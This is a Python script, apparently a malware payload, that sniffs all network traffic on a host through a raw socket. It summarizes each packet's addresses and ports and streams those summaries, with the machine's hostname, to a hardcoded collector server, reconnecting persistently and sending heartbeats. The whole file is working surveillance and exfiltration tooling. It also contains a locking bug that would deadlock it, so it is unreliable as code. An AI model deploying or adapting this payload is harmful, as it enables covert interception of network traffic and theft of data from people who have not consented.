#!/usr/bin/env python3
# sniffer_payload.py - Versión final con conexión persistente

import socket
import struct
import threading
import time
import json
import os
import sys
from datetime import datetime

SERVER_HOST = "192.168.50.146"
SERVER_PORT = 5555

class SnifferPayload:
    def __init__(self):
        self.running = True
        self.paquetes = []
        self.sock = None
        self.lock = threading.Lock()

    def conectar(self):
        while self.running:
            try:
                self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.sock.settimeout(5)
                self.sock.connect((SERVER_HOST, SERVER_PORT))
                print("[*] Conectado al servidor")
                return True
            except Exception as e:
                print(f"[!] Error conexión: {e}, reintento en 5s...")
                time.sleep(5)
        return False

    def analizar_paquete(self, raw_data):
        try:
            if len(raw_data) < 14:
                return "Paquete demasiado corto"
            
            eth_header = raw_data[:14]
            eth_proto = struct.unpack('!6s6sH', eth_header)[2]
            
            if eth_proto == 0x0800 and len(raw_data) >= 34:
                ip_header = raw_data[14:34]
                iph = struct.unpack('!BBHHHBBH4s4s', ip_header)
                ihl = (iph[0] & 0xF) * 4
                src_ip = socket.inet_ntoa(iph[8])
                dst_ip = socket.inet_ntoa(iph[9])
                protocol = iph[6]
                
                if protocol == 6:
                    if len(raw_data) >= 14 + ihl + 20:
                        tcp_header = raw_data[14+ihl:14+ihl+20]
                        src_port, dst_port = struct.unpack('!HH', tcp_header[:4])
                        return f"TCP {src_ip}:{src_port} -> {dst_ip}:{dst_port}"
                elif protocol == 17:
                    if len(raw_data) >= 14 + ihl + 8:
                        udp_header = raw_data[14+ihl:14+ihl+8]
                        src_port, dst_port = struct.unpack('!HH', udp_header[:4])
                        return f"UDP {src_ip}:{src_port} -> {dst_ip}:{dst_port}"
                elif protocol == 1:
                    return f"ICMP {src_ip} -> {dst_ip}"
                else:
                    return f"IPv4 proto {protocol} {src_ip} -> {dst_ip}"
            elif eth_proto == 0x0806:
                return "ARP (resolución de direcciones)"
            else:
                return f"Otro protocolo (0x{eth_proto:04x})"
        except Exception as e:
            return f"Error: {str(e)[:50]}"

    def enviar_paquetes(self):
        if not self.paquetes:
            return
        with self.lock:
            datos = {
                'tipo': 'sniffer',
                'hostname': socket.gethostname(),
                'timestamp': datetime.now().isoformat(),
                'paquetes': self.paquetes.copy()
            }
            self.paquetes = []
        try:
            self.sock.send(json.dumps(datos).encode('utf-8'))
            print(f"[→] Enviados {len(datos['paquetes'])} paquetes")
        except Exception as e:
            print(f"[!] Error enviando: {e}")
            self.sock = None

    def capturar_paquetes(self):
        try:
            sniffer = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.ntohs(3))
            sniffer.settimeout(1)
            print("[✓] Socket raw creado, capturando...")
        except Exception as e:
            print(f"[✗] Error: {e}. Ejecuta con sudo.")
            return

        while self.running:
            try:
                paquete = sniffer.recvfrom(65535)
                if paquete:
                    info = self.analizar_paquete(paquete[0])
                    with self.lock:
                        self.paquetes.append({
                            'timestamp': datetime.now().isoformat(),
                            'data': info
                        })
                        print(f"[+] {info}")
                        if len(self.paquetes) >= 3:
                            self.enviar_paquetes()
            except socket.timeout:
                continue
            except Exception as e:
                print(f"[!] Error capturando: {e}")

    def heartbeat(self):
        """Mantiene la conexión activa"""
        while self.running:
            time.sleep(20)
            if self.sock:
                try:
                    self.sock.send(b'ping')
                    self.sock.recv(1024)
                except:
                    self.sock = None
                    self.conectar()

    def start(self):
        if not self.conectar():
            return
        threading.Thread(target=self.heartbeat, daemon=True).start()
        self.capturar_paquetes()

if __name__ == "__main__":
    s = SnifferPayload()
    s.start()